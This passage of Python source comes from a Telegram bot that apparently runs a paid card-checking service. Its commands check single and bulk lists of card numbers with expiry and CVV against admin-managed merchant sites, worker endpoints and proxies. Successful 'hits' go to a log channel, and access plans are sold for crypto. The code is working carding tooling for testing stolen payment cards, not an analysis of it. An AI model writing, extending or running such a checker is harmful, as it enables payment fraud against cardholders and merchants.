    arg = (msg.text or "").split()
    if len(arg) < 4: return await msg.answer("Usage: <code>/keygen &lt;plan&gt; &lt;days&gt; &lt;uses&gt;</code>")
    try: plan_raw, days, maxu = arg[1].lower(), int(arg[2]), int(arg[3])
    except ValueError: return await msg.answer("Invalid args")
    if days <= 0 or maxu <= 0: return await msg.answer(f"{pe('error1')} Days and uses must be > 0")
    plan_key = resolve_plan(plan_raw)
    if not plan_key:
        return await msg.answer(f"{pe('error1')} Unknown plan: {esc(plan_raw)}")
    code = (f"X-{''.join(random.choices(string.ascii_uppercase + string.digits, k=4))}"
            f"-{''.join(random.choices(string.ascii_uppercase + string.digits, k=4))}"
            f"-{''.join(random.choices(string.ascii_uppercase + string.digits, k=4))}")
    with db() as c:
        c.execute("INSERT INTO keys(code,plan,days,max_uses,created_at) VALUES (?,?,?,?,?)",
                  (code, plan_key, days, maxu, datetime.now(timezone.utc).isoformat()))
    await msg.answer(
        f"{pe('key')} <b>Key Generated</b>\n{divider()}\n"
        f"{pe('box')} <b>Key</b> · <code>{code}</code>\n"
        f"{pe('crown')} <b>Plan</b> · {esc(plan_key)}\n"
        f"{pe('clock')} <b>Days</b> · {days}\n"
        f"{pe('bolt')} <b>Max Uses</b> · {maxu}\n{divider()}\n{pe('plus')} /redeem {code}")

@router.message(Command("maintenance"))
async def cmd_maint(msg: Message, uid: int = None):
    uid = uid if uid is not None else msg.from_user.id
    if not is_admin(uid): return
    arg = (msg.text or "").split(maxsplit=1)
    val = "1" if len(arg) > 1 and arg[1].strip().lower() in ("on", "1", "true") else "0"
    set_setting("maintenance", val)
    await msg.answer(f"{pe('warn')} <b>Maintenance {'ON' if val == '1' else 'OFF'}</b>")

@router.message(Command("lock"))
async def cmd_lock(msg: Message, uid: int = None):
    uid = uid if uid is not None else msg.from_user.id
    if not is_owner(uid): return await msg.answer(f"{pe('error1')} Owner only")
    set_setting("bot_locked", "1")
    await msg.answer(f"{pe('lock')} <b>Bot Locked</b>")

@router.message(Command("unlock"))
async def cmd_unlock(msg: Message, uid: int = None):
    uid = uid if uid is not None else msg.from_user.id
    if not is_owner(uid): return await msg.answer(f"{pe('error1')} Owner only")
    set_setting("bot_locked", "0")
    await msg.answer(f"{pe('unlock')} <b>Bot Unlocked</b>")

@router.message(Command("addadmin"))
async def cmd_addadmin(msg: Message, uid: int = None):
    uid = uid if uid is not None else msg.from_user.id
    if not is_owner(uid): return await msg.answer(f"{pe('error1')} Owner only")
    arg = (msg.text or "").split(maxsplit=1)
    if len(arg) < 2: return await msg.answer("Usage: <code>/addadmin &lt;uid1&gt; [uid2 ...]</code>")
    uids = re.findall(r"\d+", arg[1])
    if not uids: return await msg.answer("No valid UIDs found")
    added = 0
    for u in uids:
        with db() as c:
            n = c.execute("INSERT OR IGNORE INTO admins(uid,added_by,ts) VALUES (?,?,?)",
                          (int(u), uid, datetime.now(timezone.utc).isoformat())).rowcount
        if n > 0: added += 1
    await msg.answer(f"{pe('check')} <b>Admins added</b> · {added}")

@router.message(Command("addowner"))
async def cmd_addowner(msg: Message, uid: int = None):
    uid = uid if uid is not None else msg.from_user.id
    if not is_owner(uid): return await msg.answer(f"{pe('error1')} Owner only")
    arg = (msg.text or "").split(maxsplit=1)
    if len(arg) < 2: return await msg.answer("Usage: <code>/addowner &lt;uid1&gt; [uid2 ...]</code>")
    uids = re.findall(r"\d+", arg[1])
    if not uids: return await msg.answer("No valid UIDs found")
    added = 0
    for u in uids:
        with db() as c:
            n = c.execute("INSERT OR IGNORE INTO owners(uid,added_by,ts) VALUES (?,?,?)",
                          (int(u), uid, datetime.now(timezone.utc).isoformat())).rowcount
        if n > 0: added += 1
    await msg.answer(f"{pe('check')} <b>Owners added</b> · {added}")

@router.message(Command("totalusers"))
async def cmd_totalusers(msg: Message, uid: int = None):
    uid = uid if uid is not None else msg.from_user.id
    if not is_admin(uid): return
    with db() as c:
        total = c.execute("SELECT COUNT(*) AS n FROM users").fetchone()["n"]
        banned = c.execute("SELECT COUNT(*) AS n FROM users WHERE banned=1").fetchone()["n"]
        paid = c.execute("SELECT COUNT(*) AS n FROM users WHERE plan != 'free'").fetchone()["n"]
    await msg.answer(
        f"{pe('box')} <b>Total Users</b>\n{divider()}\n"
        f"{pe('user')} <b>Total</b> · {total}\n"
        f"{pe('ban')} <b>Banned</b> · {banned}\n"
        f"{pe('crown')} <b>Paid</b> · {paid}\n"
        f"{pe('approve2')} <b>Free</b> · {total - paid}\n{divider()}\n{pe('user')} {DEV_TAG}")

@router.message(Command("logs"))
async def cmd_logs(msg: Message, uid: int = None):
    uid = uid if uid is not None else msg.from_user.id
    if not is_admin(uid): return
    with db() as c:
        rows = c.execute("SELECT cc, response FROM logs ORDER BY id DESC LIMIT 20").fetchall()
    if not rows: return await msg.answer(f"{pe('error1')} No logs")
    lines = [f"{pe('box')} <b>Logs</b>\n{divider()}"]
    for r in rows:
        lines.append(f"{pe('cross')} <code>{esc(r['cc'][-4:])} · {esc(str(r['response'])[:60])}</code>")
    lines.append(f"{divider()}\n{pe('user')} {DEV_TAG}")
    await msg.answer("\n".join(lines))

# ══════════════════════════════════════════════════════════════════════════════
#  ADMIN INPUT PROCESSOR
# ══════════════════════════════════════════════════════════════════════════════
async def _add_force_channel(chat_ref: str):
    try:
        chat = await bot.get_chat(chat_ref)
        chat_id = str(chat.id)
        title = chat.title or str(chat_id)
        invite_link = ""
        if chat.username: invite_link = f"https://t.me/{chat.username}"
        elif chat.invite_link: invite_link = chat.invite_link
        if not invite_link:
            try:
                link = await bot.create_chat_invite_link(chat.id)
                invite_link = link.invite_link
            except: pass
        with db() as c:
            c.execute(
                "INSERT INTO force_channels(chat_id, title, invite_link, enabled) VALUES (?,?,?,1) "
                "ON CONFLICT(chat_id) DO UPDATE SET title=excluded.title, invite_link=excluded.invite_link, enabled=1",
                (chat_id, title, invite_link))
        return True, f"{title} ({chat_id})"
    except Exception as e:
        return False, str(e)

async def _process_admin_input(msg: Message, uid: int, state: dict, text: str):
    t = state.get("type")
    if t == "setproxy": return await _bulk_add_proxies(msg, text, uid)
    if not is_admin(uid): return await msg.answer(f"{pe('error1')} Admin only")

    if t == "addsite": await _bulk_add_sites(msg, text, uid)
    elif t == "delsite": await _bulk_del_sites(msg, text, uid)
    elif t == "endpoint_add": await _bulk_add_endpoints(msg, text, uid)
    elif t == "endpoint_del": await _bulk_del_endpoints(msg, text, uid)
    elif t == "fj_add":
        ok, info = await _add_force_channel(text.strip())
        if ok: await msg.answer(f"{pe('check')} <b>Channel added</b>\n<code>{esc(info)}</code>")
        else: await msg.answer(f"{pe('error1')} <b>Failed</b>\n<code>{esc(info)}</code>\n<i>Bot must be admin.</i>")
    elif t == "fj_del":
        chat_ref = text.strip()
        try:
            chat = await bot.get_chat(chat_ref); chat_id = str(chat.id)
        except: chat_id = chat_ref
        with db() as c: n = c.execute("DELETE FROM force_channels WHERE chat_id=?", (chat_id,)).rowcount
        await msg.answer(f"{pe('check')} Removed {n} channel(s) · <code>{esc(chat_id)}</code>")
    elif t == "hit_channel":
        val = text.strip(); val = "" if val == "-" else val
        set_setting("hit_log_channel", val)
        await msg.answer(f"{pe('check')} Hit log: <code>{esc(val or 'disabled')}</code>")
    elif t == "feedback_group":
        val = text.strip(); val = "" if val == "-" else val
        set_setting("feedback_group", val)
        await msg.answer(f"{pe('check')} Feedback: <code>{esc(val or 'disabled')}</code>")
    elif t == "notify_channel":
        val = text.strip(); val = "" if val == "-" else val
        set_setting("notify_channel", val)
        await msg.answer(f"{pe('check')} Notify: <code>{esc(val or 'disabled')}</code>")
    elif t == "worker_url":
        set_setting("worker_url", text.strip())
        await msg.answer(f"{pe('check')} Worker URL: <code>{esc(text.strip())}</code>")
    elif t == "worker_key":
        set_setting("worker_key", text.strip())
        await msg.answer(f"{pe('check')} Worker key saved")
    elif t == "testcard":
        cc = normalize_cc(text.strip())
        if not cc: return await msg.answer(f"{pe('error1')} Invalid card format\n<code>num|mm|yy|cvv</code>")
        set_setting("test_card", cc)
        await msg.answer(f"{pe('check')} Test card set: <code>{esc(cc)}</code>")
    elif t == "testproxy":
        val = text.strip()
        if val == "-":
            set_setting("test_proxy", "")
            return await msg.answer(f"{pe('check')} Test proxy cleared")
        p = norm_proxy(val)
        if not p: return await msg.answer(f"{pe('error1')} Invalid proxy")
        set_setting("test_proxy", p)
        await msg.answer(f"{pe('check')} Test proxy set: <code>{esc(p)}</code>")
    else: await msg.answer(f"{pe('error1')} Unknown state")

# ══════════════════════════════════════════════════════════════════════════════
#  CALLBACKS
# ══════════════════════════════════════════════════════════════════════════════
@router.callback_query()
async def handle_cb(cb: CallbackQuery):
    data = cb.data or ""
    uid = cb.from_user.id

    if data == "verify_join":
        if await check_force_sub(uid):
            await cb.answer("Verified ✓")
            if cb.message:
                await _start_flow(cb.message, uid, cb.from_user.username or "", cb.from_user.full_name or "")
        else: await cb.answer("Not joined yet", show_alert=True)
        return

    if data == "proxy_add":
        _pending_state[uid] = {"type": "setproxy"}
        if cb.message:
            await cb.message.answer(f"{pe('plus')} <b>Send proxy (one per line)</b>\nUse /cancel to abort.")
        await cb.answer(); return

    if data == "cancel":
        _pending_state.pop(uid, None)
        ev = _mass_tasks.get(cb.message.chat.id if cb.message else 0)
        if ev: ev.set()
        await cb.answer("Cancelling..."); return

    if data.startswith("rechk:"):
        cc = data.split(":", 1)[1]
        await cb.answer("Rechecking...")
        if cb.message is None: return
        await do_single(cb.message, cc, uid); return

    if data.startswith("save:"):
        cc = data.split(":", 1)[1]
        with db() as c:
            c.execute("INSERT OR IGNORE INTO saved_cards(uid,cc,ts) VALUES (?,?,?)",
                      (uid, cc, datetime.now(timezone.utc).isoformat()))
        await cb.answer("Saved ✓"); return

    # ── Site review buttons ──
    if data.startswith("site_keep:"):
        token = data.split(":", 1)[1]
        with db() as c:
            r = c.execute("SELECT url FROM sites WHERE review_token=?", (token,)).fetchone()
            if not r: await cb.answer("Site not found", show_alert=True); return
            c.execute("UPDATE sites SET needs_review=0, review_reason='', review_raw='', review_token='', flagged_at='' WHERE url=?", (r["url"],))
        await cb.answer("Site kept ✓")
        if cb.message:
            try: await cb.message.edit_text(f"{pe('check')} <b>Site kept</b>\n<code>{esc(r['url'])}</code>")
            except: pass
        return

    if data.startswith("site_del:"):
        token = data.split(":", 1)[1]
        with db() as c:
            r = c.execute("SELECT url FROM sites WHERE review_token=?", (token,)).fetchone()
            if not r: await cb.answer("Site not found", show_alert=True); return
            c.execute("DELETE FROM sites WHERE url=?", (r["url"],))
        await cb.answer("Site deleted")
        if cb.message:
            try: await cb.message.edit_text(f"{pe('cross')} <b>Site deleted</b>\n<code>{esc(r['url'])}</code>")
            except: pass
        return

    if data == "menu_checker" and cb.message:
        await cb.message.answer(f"{pe('bolt')} <b>Use /sh &lt;cc&gt; or /msh &lt;list&gt;</b>")
    elif data == "menu_plans" and cb.message: await cb.message.answer(fmt_plans())
    elif data == "menu_profile" and cb.message: await cb.message.answer(fmt_profile(uid))
    elif data == "menu_bin" and cb.message: await cb.message.answer(f"{pe('search')} <b>Use /bin &lt;6 digits&gt;</b>")
    elif data == "menu_buy" and cb.message: await cb.message.answer(
        f"{pe('card')} <b>Buy Plans</b>\n{divider()}\n"
        f"{pe('diamond')} Crypto only · USDT / TON\n"
        f"{pe('send')} Contact · {DEV_TAG}\n{divider()}\n"
        f"Use <code>/redeem KEY</code> after purchase.")
    elif data == "menu_fb" and cb.message: await cb.message.answer(f"{pe('chat')} <b>Use /feedback &lt;text&gt;</b>")

    elif data == "admin_panel":
        if not is_admin(uid): await cb.answer("Admin only", show_alert=True); return
        if cb.message:
            try: await cb.message.edit_text(admin_text(), reply_markup=admin_kb())
            except TelegramBadRequest:
                await cb.message.answer(admin_text(), reply_markup=admin_kb())
        await cb.answer(); return

    elif data.startswith("adm:"):
        if not is_admin(uid): await cb.answer("Admin only", show_alert=True); return
        action = data.split(":", 1)[1]

        if action == "channels" and cb.message:
            try: await cb.message.edit_text(f"{pe('send')} <b>Channels</b>\n{divider()}", reply_markup=channels_kb())
            except TelegramBadRequest: await cb.message.answer(f"{pe('send')} <b>Channels</b>\n{divider()}", reply_markup=channels_kb())
            await cb.answer(); return

        if action == "settings" and cb.message:
            try: await cb.message.edit_text(f"{pe('warn')} <b>Settings</b>\n{divider()}", reply_markup=settings_kb())
            except TelegramBadRequest: await cb.message.answer(f"{pe('warn')} <b>Settings</b>\n{divider()}", reply_markup=settings_kb())
            await cb.answer(); return

        if action == "endpoints" and cb.message:
            try: await cb.message.edit_text(f"{pe('globe')} <b>Endpoints</b>\n{divider()}", reply_markup=endpoints_kb())
            except TelegramBadRequest: await cb.message.answer(f"{pe('globe')} <b>Endpoints</b>\n{divider()}", reply_markup=endpoints_kb())
            await cb.answer(); return

        if action == "addsite":
            _pending_state[uid] = {"type": "addsite"}
            if cb.message: await cb.message.answer(f"{pe('globe')} <b>Add Site(s)</b>\nSend one per line / .txt\nUse /cancel to abort.")
            await cb.answer(); return

        if action == "delsite":
            _pending_state[uid] = {"type": "delsite"}
            if cb.message: await cb.message.answer(f"{pe('cross')} <b>Remove Site(s)</b>\nSend one per line / .txt\nUse /cancel to abort.")
            await cb.answer(); return

        if action == "ep_add":
            _pending_state[uid] = {"type": "endpoint_add"}
            if cb.message: await cb.message.answer(
                f"{pe('globe')} <b>Add Endpoint(s)</b>\n{divider()}\n"
                f"Send one per line / .txt file.\nExample: <code>http://103.83.87.12:8081/</code>\nUse /cancel to abort.")
            await cb.answer(); return

        if action == "ep_del":
            _pending_state[uid] = {"type": "endpoint_del"}
            if cb.message: await cb.message.answer(f"{pe('cross')} <b>Remove Endpoint(s)</b>\nSend one per line / .txt.\nUse /cancel to abort.")
            await cb.answer(); return

        if action == "ep_list" and cb.message:
            rows = get_endpoints_all()
            if not rows: await cb.message.answer(f"{pe('error1')} No endpoints configured")
            else:
                lines = [f"{pe('globe')} <b>Endpoints ({len(rows)})</b>\n{divider()}"]
                for r in rows[:30]:
                    st = "🟢" if r["enabled"] else "🔴"
                    lines.append(f"{st} <code>{esc(r['url'])}</code>")
                lines.append(f"{divider()}\n{pe('user')} {DEV_TAG}")
                await cb.message.answer("\n".join(lines)[:4000])
            await cb.answer(); return

        if action == "fj_add":
            _pending_state[uid] = {"type": "fj_add"}
            if cb.message: await cb.message.answer(
                f"{pe('plus')} <b>Add Force-Join Channel</b>\nSend <code>@username</code> or <code>-1001234567890</code>\n"
                f"<i>Bot must be admin.</i>\nUse /cancel to abort.")
            await cb.answer(); return

        if action == "fj_del":
            _pending_state[uid] = {"type": "fj_del"}
            if cb.message: await cb.message.answer(f"{pe('cross')} <b>Remove Force-Join</b>\nSend @username or -100...\nUse /cancel to abort.")
            await cb.answer(); return

        if action == "fj_list" and cb.message:
            with db() as c:
                rows = c.execute("SELECT chat_id, title, invite_link, enabled FROM force_channels ORDER BY id").fetchall()
            if not rows: await cb.message.answer(f"{pe('error1')} No force-join channels set")
            else:
                lines = [f"{pe('send')} <b>Force Join ({len(rows)})</b>\n{divider()}"]
                for r in rows:
                    st = "🟢" if r["enabled"] else "🔴"
                    lines.append(f"{st} <b>{esc(r['title'] or r['chat_id'])}</b>\n   <code>{esc(r['chat_id'])}</code>\n   <code>{esc(r['invite_link'] or '—')}</code>")
                lines.append(f"{divider()}\n{pe('user')} {DEV_TAG}")
                await cb.message.answer("\n".join(lines)[:4000])
            await cb.answer(); return

        if action == "hit":
            _pending_state[uid] = {"type": "hit_channel"}
            if cb.message: await cb.message.answer(f"{pe('bolt')} <b>Hit Log Channel</b>\nSend -100... or @username\n<code>-</code> to disable\nUse /cancel to abort.")
            await cb.answer(); return

        if action == "fb":
            _pending_state[uid] = {"type": "feedback_group"}
            if cb.message: await cb.message.answer(f"{pe('send')} <b>Feedback Group</b>\nSend -100... or @username\n<code>-</code> to disable\nUse /cancel to abort.")
            await cb.answer(); return

        if action == "notify":
            _pending_state[uid] = {"type": "notify_channel"}
            if cb.message: await cb.message.answer(f"{pe('bell')} <b>Public Notify Channel</b>\nSend -100... or @username\n<code>-</code> to disable\nUse /cancel to abort.")
            await cb.answer(); return

        if action == "worker":
            _pending_state[uid] = {"type": "worker_url"}
            if cb.message: await cb.message.answer(f"{pe('globe')} <b>Worker URL</b>\nSend full URL like <code>http://1.2.3.4:8081/check</code>\nUse /cancel to abort.")
            await cb.answer(); return

        if action == "workerkey":
            _pending_state[uid] = {"type": "worker_key"}
            if cb.message: await cb.message.answer(f"{pe('key')} <b>Worker Key</b>\nSend API key\nUse /cancel to abort.")
            await cb.answer(); return

        if action == "testcard":
            _pending_state[uid] = {"type": "testcard"}
            cur = get_setting("test_card", DEFAULT_TEST_CARD)
            if cb.message: await cb.message.answer(
                f"{pe('card')} <b>Test Card</b>\n{divider()}\nCurrent: <code>{esc(cur)}</code>\n\n"
                f"Send new card <code>num|mm|yy|cvv</code>\nExample: <code>4111111111111111|12|30|123</code>\nUse /cancel to abort.")
            await cb.answer(); return

        if action == "testproxy":
            _pending_state[uid] = {"type": "testproxy"}
            cur = get_setting("test_proxy", "")
            if cb.message: await cb.message.answer(
                f"{pe('globe')} <b>Test Proxy</b>\n{divider()}\nCurrent: <code>{esc(cur or 'none')}</code>\n\n"
                f"Send <code>host:port:user:pass</code>\n<code>-</code> to clear\nUse /cancel to abort.")
            await cb.answer(); return

        mapping = {
            "giveplan": "Usage: <code>/giveplan &lt;uid&gt; &lt;plan&gt; &lt;days&gt;</code>",
            "givecredit": "Usage: <code>/givecredit &lt;uid&gt; &lt;amt&gt;</code>",
            "bc": "Usage: <code>/broadcast &lt;text&gt;</code>",
            "keygen": "Usage: <code>/keygen &lt;plan&gt; &lt;days&gt; &lt;uses&gt;</code>",
            "ban": "Usage: <code>/ban &lt;uid&gt;</code> | <code>/unban &lt;uid&gt;</code>",
            "admins": "Usage: <code>/addadmin &lt;uid&gt;</code> | <code>/addowner &lt;uid&gt;</code>",
            "maint": "Usage: <code>/maintenance on|off</code>",
            "lock": "Usage: <code>/lock</code> | <code>/unlock</code>",
        }
        if action == "sites" and cb.message: await cmd_sites(cb.message, uid)
        elif action == "users" and cb.message: await cmd_totalusers(cb.message, uid)
        elif action == "logs" and cb.message: await cmd_logs(cb.message, uid)
        elif action == "checksites" and cb.message: await cmd_checksites(cb.message, uid)
        elif action == "reviewsites" and cb.message: await cmd_reviewsites(cb.message, uid)
        elif cb.message: await cb.message.answer(mapping.get(action, "Unknown action"))
        await cb.answer(); return

    await cb.answer()

# ══════════════════════════════════════════════════════════════════════════════
#  FILE + TEXT FALLBACK
# ══════════════════════════════════════════════════════════════════════════════
@router.message(F.document)
async def handle_doc(msg: Message):
    uid = msg.from_user.id
    ensure_user(uid, msg.from_user.username or "", msg.from_user.full_name or "")
    doc = msg.document
    pending = _pending_state.get(uid)

    if pending:
        ptype = pending.get("type")
        try:
            buf = await bot.download(doc.file_id)
            raw = buf.read().decode("utf-8", "ignore")
        except Exception as e:
            return await msg.answer(f"{pe('error1')} File error: {esc(e)}")
        _pending_state.pop(uid, None)
        if ptype == "setproxy": return await _bulk_add_proxies(msg, raw, uid)
        if ptype == "addsite": return await _bulk_add_sites(msg, raw, uid)
        if ptype == "delsite": return await _bulk_del_sites(msg, raw, uid)
        if ptype == "endpoint_add": return await _bulk_add_endpoints(msg, raw, uid)
        if ptype == "endpoint_del": return await _bulk_del_endpoints(msg, raw, uid)
        return await msg.answer(f"{pe('warn')} Pending action doesn't accept files.")

    await _process_document(doc, msg, uid)

@router.message(F.text)
async def handle_text(msg: Message):
    uid = msg.from_user.id
    ensure_user(uid, msg.from_user.username or "", msg.from_user.full_name or "")
    text = (msg.text or "").strip()
    if not text: return

    if uid in _pending_state:
        state = _pending_state.pop(uid)
        await _process_admin_input(msg, uid, state, text)
        return

    if text.startswith("/"): return

    cards = parse_cards(text)
    if cards:
        if len(cards) == 1: await do_single(msg, cards[0], uid)
        else: await do_mass(msg, cards, uid)

# ══════════════════════════════════════════════════════════════════════════════
#  HEALTH SERVER + MAIN
# ══════════════════════════════════════════════════════════════════════════════
async def _health(request):
    return web.json_response({"ok": True, "ts": time.time()})

async def _run_health():
    app = web.Application()
    app.router.add_get("/", _health)
    app.router.add_get("/health", _health)
    runner = web.AppRunner(app)
    await runner.setup()
    site = web.TCPSite(runner, "0.0.0.0", int(os.getenv("PORT", "8080")))
    await site.start()
    log.info("Health server listening on :%s", os.getenv("PORT", "8080"))

async def main():
    if not BOT_TOKEN:
        log.error("BOT_TOKEN is required"); sys.exit(1)
    init_db()
    log.info("DB initialized at %s", DB_PATH)
    try:
        await bot.set_my_commands([
            BotCommand(command="start", description="Start"),
            BotCommand(command="sh", description="Single check <cc>"),
            BotCommand(command="msh", description="Mass check <list>"),
            BotCommand(command="bin", description="BIN lookup"),
            BotCommand(command="profile", description="Profile & usage"),
            BotCommand(command="plans", description="Plans"),
            BotCommand(command="redeem", description="Redeem key"),
            BotCommand(command="proxy", description="Add proxies"),
            BotCommand(command="feedback", description="Send feedback"),
            BotCommand(command="cancel", description="Cancel mass"),
        ])
    except Exception as e: log.warning(f"set_my_commands: {e}")
    asyncio.create_task(_run_health())
    try:
        await dp.start_polling(bot, allowed_updates=dp.resolve_used_update_types())
    finally:
        if _http and not _http.closed: await _http.close()

if __name__ == "__main__":
    asyncio.run(main())
